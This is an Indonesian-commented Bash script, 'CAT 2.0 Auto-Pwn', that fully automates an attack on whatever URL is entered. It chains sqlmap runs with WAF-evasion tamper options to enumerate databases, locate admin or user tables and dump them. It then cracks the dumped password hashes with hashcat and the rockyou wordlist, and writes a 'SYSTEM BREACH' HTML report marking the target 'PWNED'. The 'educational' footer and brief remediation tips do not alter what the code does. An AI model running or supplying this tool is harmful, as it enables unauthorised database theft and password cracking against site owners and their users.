#!/usr/bin/env bash
# ==================================================
# CAT 2.0 AUTO-PWN (100% OTOMATIS)
# Cukup masukkan URL, script bekerja sendiri.
# ==================================================

set -euo pipefail

# --- Warna ---
RED='\033[0;31m'; GREEN='\033[0;32m'; CYAN='\033[0;36m'; YELLOW='\033[1;33m'; NC='\033[0m'

clear
echo -e "${CYAN}=================================================${NC}"
echo -e "${CYAN}        CAT 2.0 AUTO-PWN (FULL OTOMATIS)        ${NC}"
echo -e "${CYAN}=================================================${NC}"

# --- Cek Dependency ---
for cmd in sqlmap curl; do
  if ! command -v $cmd >/dev/null 2>&1; then
    echo -e "${RED}[!] $cmd tidak ditemukan. Install dulu!${NC}"; exit 1
  fi
done

# --- Setup Folder & Wordlist ---
REPORT_DIR="report_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$REPORT_DIR"
LOG_FILE="$REPORT_DIR/sqlmap_log.txt"
WORDLIST="/usr/share/wordlists/rockyou.txt"

# Cek wordlist (buat cracking)
if [ ! -f "$WORDLIST" ]; then
    echo -e "${YELLOW}[!] Wordlist rockyou.txt tidak ada. Cracking password akan di-skip.${NC}"
    HAS_WORDLIST=false
else
    HAS_WORDLIST=true
fi

# ==========================================
# INPUT USER (CUMA URL)
# ==========================================
echo -e "${YELLOW}Masukkan URL Target (contoh: http://target.com/c/adm/act_login):${NC}"
echo -ne "${CYAN}> ${NC}"
read -r TARGET_URL

if [[ -z "${TARGET_URL// }" ]]; then
  echo -e "${RED}[!] URL tidak boleh kosong.${NC}"
  exit 1
fi

echo -e "\n${CYAN}[*] Memulai proses otomatis...${NC}"
COMMON_ARGS=( --level=1 --risk=1 --tamper=space2comment,between --delay=1 --timeout=15 --threads=10 --batch --random-agent )

# ==========================================
# FASE 1: DETEKSI DATABASE
# ==========================================
echo -e "\n${GREEN}[*] FASE 1: Mencari Database...${NC}"
sqlmap -u "$TARGET_URL" "${COMMON_ARGS[@]}" --dbs --forms --crawl=1 -v 1 | tee -a "$LOG_FILE" > /dev/null

# Ekstrak nama database dari log (mengabaikan db sistem)
DB_NAME=$(grep -E "^\s*\[\*\]\s+[a-zA-Z0-9_]+$" "$LOG_FILE" | grep -vE "information_schema|mysql|performance_schema|sys" | head -n 1 | awk '{print $2}')

if [ -z "$DB_NAME" ]; then
    echo -e "${RED}[!] Gagal mendeteksi database secara otomatis.${NC}"
    echo -e "${YELLOW}[i] Coba cek log manual: $LOG_FILE${NC}"
    exit 1
fi
echo -e "${GREEN}[✓] Database ditemukan: ${DB_NAME}${NC}"

# ==========================================
# FASE 2: DETEKSI TABEL ADMIN
# ==========================================
echo -e "\n${GREEN}[*] FASE 2: Mencari Tabel Admin di '${DB_NAME}'...${NC}"
sqlmap -u "$TARGET_URL" "${COMMON_ARGS[@]}" -D "$DB_NAME" --tables --forms --crawl=1 -v 1 | tee -a "$LOG_FILE" > /dev/null

# Cari tabel yang namanya mengandung kata admin/user
TABLE_NAME=$(grep -E "^\| [a-zA-Z0-9_]+" "$LOG_FILE" | awk '{print $2}' | grep -iE "admin|user|login|auth|akun" | head -n 1)

# Kalau gak ketemu, ambil tabel pertama aja
if [ -z "$TABLE_NAME" ]; then
    TABLE_NAME=$(grep -E "^\| [a-zA-Z0-9_]+" "$LOG_FILE" | awk '{print $2}' | head -n 1)
fi

if [ -z "$TABLE_NAME" ]; then
    echo -e "${RED}[!] Gagal mendeteksi tabel.${NC}"; exit 1
fi
echo -e "${GREEN}[✓] Tabel ditemukan: ${TABLE_NAME}${NC}"

# ==========================================
# FASE 3: DUMP DATA & CRACK
# ==========================================
echo -e "\n${GREEN}[*] FASE 3: Dump Data & Ekstraksi Admin...${NC}"
DUMP_CSV="$REPORT_DIR/dump_data.csv"
sqlmap -u "$TARGET_URL" "${COMMON_ARGS[@]}" -D "$DB_NAME" -T "$TABLE_NAME" --dump --forms --crawl=1 -v 1 | tee -a "$LOG_FILE" > /dev/null

# Cari file CSV hasil dump dari sqlmap
SQLMAP_CSV=$(find ~/.sqlmap/output -name "${DB_NAME}_${TABLE_NAME}.csv" 2>/dev/null | head -n 1)
if [ -n "$SQLMAP_CSV" ] && [ -f "$SQLMAP_CSV" ]; then
    cp "$SQLMAP_CSV" "$DUMP_CSV"
    echo -e "${GREEN}[✓] Dump berhasil disimpan: $DUMP_CSV${NC}"
else
    echo -e "${RED}[!] Dump CSV tidak ditemukan, data mentah ada di log.${NC}"
    cp "$LOG_FILE" "$DUMP_CSV"
fi

# --- CRACKING PASSWORD (Kalau ada hashcat) ---
CRACKED_TXT="$REPORT_DIR/passwords_cracked.txt"
if command -v hashcat >/dev/null 2>&1 && [ "$HAS_WORDLIST" = true ]; then
    echo -e "\n${GREEN}[*] Mencoba Crack Password...${NC}"
    # Ambil hash dari kolom yg namanya mengandung "pass"
    tail -n +2 "$DUMP_CSV" | awk -F',' '{print $NF}' | tr -d '"' > "$REPORT_DIR/hashes.txt"
    FIRST_HASH=$(head -n 1 "$REPORT_DIR/hashes.txt")
    
    # Deteksi tipe hash
    MODE="0" # Default MD5
    if [[ ${#FIRST_HASH} -eq 60 ]]; then MODE="3200"; fi # Bcrypt
    
    hashcat -m "$MODE" "$REPORT_DIR/hashes.txt" "$WORDLIST" --force --potfile-path="$REPORT_DIR/hashcat.potfile" -o "$CRACKED_TXT" 2>/dev/null || true
    echo -e "${GREEN}[✓] Proses cracking selesai.${NC}"
fi

# ==========================================
# FASE 4: GENERATE LAPORAN HTML (CYBERPUNK STYLE)
# ==========================================
echo -e "\n${CYAN}[*] Membuat Laporan HTML...${NC}"
HTML_FILE="$REPORT_DIR/LAPORAN_HACKER.html"

# Parse data CSV untuk ditampilkan di tabel HTML
TABLE_ROWS=""
if [ -f "$DUMP_CSV" ]; then
    # Ambil max 20 baris biar HTML gak berat
    ROW_COUNT=0
    while IFS= read -r line && [ $ROW_COUNT -lt 20 ]; do
        # Skip header
        if [ $ROW_COUNT -eq 0 ]; then ROW_COUNT=$((ROW_COUNT+1)); continue; fi
        
        # Format baris jadi <td>
        ROW_HTML=$(echo "$line" | sed 's/,/<\/td><td>/g; s/"//g')
        TABLE_ROWS+="<tr><td>${ROW_HTML}</td></tr>\n"
        ROW_COUNT=$((ROW_COUNT+1))
    done < "$DUMP_CSV"
fi

# HTML Template
cat <<EOF > "$HTML_FILE"
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SYSTEM BREACH - CAT 2.0</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&display=swap');
        
        :root {
            --bg: #0a0a0a;
            --primary: #00ff41;
            --secondary: #ff003c;
            --accent: #0f3460;
            --text: #e0e0e0;
        }

        body {
            font-family: 'Share Tech Mono', monospace;
            background-color: var(--bg);
            color: var(--text);
            margin: 0;
            padding: 20px;
            background-image: 
                linear-gradient(rgba(0, 255, 65, 0.03) 1px, transparent 1px),
                linear-gradient(90deg, rgba(0, 255, 65, 0.03) 1px, transparent 1px);
            background-size: 20px 20px;
        }

        .container {
            max-width: 1100px;
            margin: auto;
            background: rgba(10, 10, 10, 0.95);
            border: 1px solid var(--primary);
            box-shadow: 0 0 20px rgba(0, 255, 65, 0.2);
            padding: 30px;
            position: relative;
        }

        /* Efek garis pojok */
        .container::before, .container::after {
            content: '';
            position: absolute;
            width: 20px; height: 20px;
            border: 2px solid var(--primary);
        }
        .container::before { top: -1px; left: -1px; border-right: 0; border-bottom: 0; }
        .container::after { bottom: -1px; right: -1px; border-left: 0; border-top: 0; }

        h1 {
            color: var(--primary);
            text-align: center;
            font-size: 2em;
            text-transform: uppercase;
            letter-spacing: 2px;
            text-shadow: 0 0 10px rgba(0, 255, 65, 0.5);
            border-bottom: 2px dashed var(--primary);
            padding-bottom: 15px;
        }

        .alert {
            background: rgba(255, 0, 60, 0.1);
            border: 1px solid var(--secondary);
            color: var(--secondary);
            padding: 15px;
            text-align: center;
            font-weight: bold;
            margin-bottom: 30px;
            animation: pulse 2s infinite;
        }

        @keyframes pulse {
            0% { box-shadow: 0 0 0 0 rgba(255, 0, 60, 0.4); }
            70% { box-shadow: 0 0 0 10px rgba(255, 0, 60, 0); }
            100% { box-shadow: 0 0 0 0 rgba(255, 0, 60, 0); }
        }

        .info-grid {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            margin-bottom: 30px;
        }

        .info-box {
            background: #111;
            border-left: 4px solid var(--primary);
            padding: 15px;
        }

        .info-box p { margin: 5px 0; }
        .info-box span { color: var(--primary); font-weight: bold; }

        h2 {
            color: var(--primary);
            border-left: 4px solid var(--primary);
            padding-left: 10px;
            margin-top: 30px;
        }

        table {
            width: 100%;
            border-collapse: collapse;
            margin-top: 20px;
            font-size: 14px;
            background: #111;
        }

        th, td {
            padding: 12px;
            text-align: left;
            border: 1px solid #333;
        }

        th {
            background: var(--primary);
            color: #000;
            text-transform: uppercase;
        }

        tr:hover { background: rgba(0, 255, 65, 0.1); }

        .cracked { color: var(--primary); font-weight: bold; }
        .failed { color: var(--secondary); }

        .terminal {
            background: #000;
            padding: 20px;
            border: 1px solid #333;
            color: var(--primary);
            font-size: 12px;
            overflow-x: auto;
            margin-top: 20px;
        }

        .terminal pre { margin: 0; white-space: pre-wrap; }

        .footer {
            text-align: center;
            margin-top: 40px;
            font-size: 12px;
            color: #666;
            border-top: 1px solid #333;
            padding-top: 20px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>⚠️ SYSTEM BREACH DETECTED ⚠️</h1>
        
        <div class="alert">
            CRITICAL VULNERABILITY: SQL INJECTION FOUND
        </div>

        <div class="info-grid">
            <div class="info-box">
                <p>Target URL : <span>$TARGET_URL</span></p>
                <p>Database : <span>$DB_NAME</span></p>
                <p>Tabel : <span>$TABLE_NAME</span></p>
            </div>
            <div class="info-box">
                <p>Waktu Eksekusi : <span>$(date)</span></p>
                <p>Metode : <span>Automatic SQLMap Dump</span></p>
                <p>Status : <span style="color:var(--secondary);">PWNED</span></p>
            </div>
        </div>

        <h2>💀 Data Terekstraksi (Max 20 Baris)</h2>
        <table>
            <thead>
                <tr>
                    <!-- Header otomatis dari CSV -->
                    $(head -n 1 "$DUMP_CSV" | sed 's/,/<\/th><th>/g; s/"//g' | sed 's/^/<th>/' | sed 's/$/<\/th>/')
                </tr>
            </thead>
            <tbody>
                ${TABLE_ROWS:-<tr><td colspan="5" class="failed">Tidak ada data yang berhasil di-dump.</td></tr>}
            </tbody>
        </table>

        <h2>🔑 Password Di-crack (Hashcat)</h2>
        <div class="terminal">
            <pre>
$(if [ -f "$CRACKED_TXT" ]; then cat "$CRACKED_TXT" | sed 's/:/ => /'; else echo "Tidak ada password yang berhasil di-crack."; fi)
            </pre>
        </div>

        <h2>🛠️ Rekomendasi Perbaikan</h2>
        <ul style="line-height: 1.8;">
            <li>Gunakan <strong>Prepared Statements (PDO / MySQLi)</strong> untuk mencegah SQL Injection.</li>
            <li>Terapkan <strong>WAF (Web Application Firewall)</strong>.</li>
            <li>Ganti algoritma hash dari MD5 ke <strong>Bcrypt / Argon2</strong>.</li>
            <li>Batasi akses ke halaman administrator.</li>
        </ul>

        <div class="footer">
            Generated by CAT 2.0 Auto-Pwn Script | For Educational Purposes Only
        </div>
    </div>
</body>
</html>
EOF

echo -e "\n${GREEN}=================================================${NC}"
echo -e "${GREEN}[✓] PROSES SELESAI!${NC}"
echo -e "${GREEN}[✓] Laporan Hacker : $HTML_FILE${NC}"
echo -e "${GREEN}[✓] Data CSV       : $DUMP_CSV${NC}"
echo -e "${GREEN}=================================================${NC}"
echo -e "${YELLOW}Silakan buka file HTML di browser untuk melihat hasilnya.${NC}"
